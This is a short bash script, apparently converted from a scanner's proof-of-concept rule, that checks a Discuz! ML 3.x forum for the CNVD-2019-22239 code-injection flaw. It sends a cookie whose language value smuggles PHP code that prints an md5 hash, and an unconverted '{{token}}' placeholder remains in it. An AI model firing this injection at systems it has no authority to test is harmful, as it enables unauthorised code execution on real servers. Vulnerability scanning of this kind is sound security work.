#!/bin/bash
# Converted from pocs\discuz-ml3x-cnvd-2019-22239.yml

r1=$(( $RANDOM % (1000000000 - 800000000) + 800000000 ))

echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/forum.php"

echo "Using ./bin/httpie.exe to run rule r1..."
./bin/httpie.exe GET "$1/forum.php" "Cookie:{{token}}language=sc'.print(md5($r1)).'"
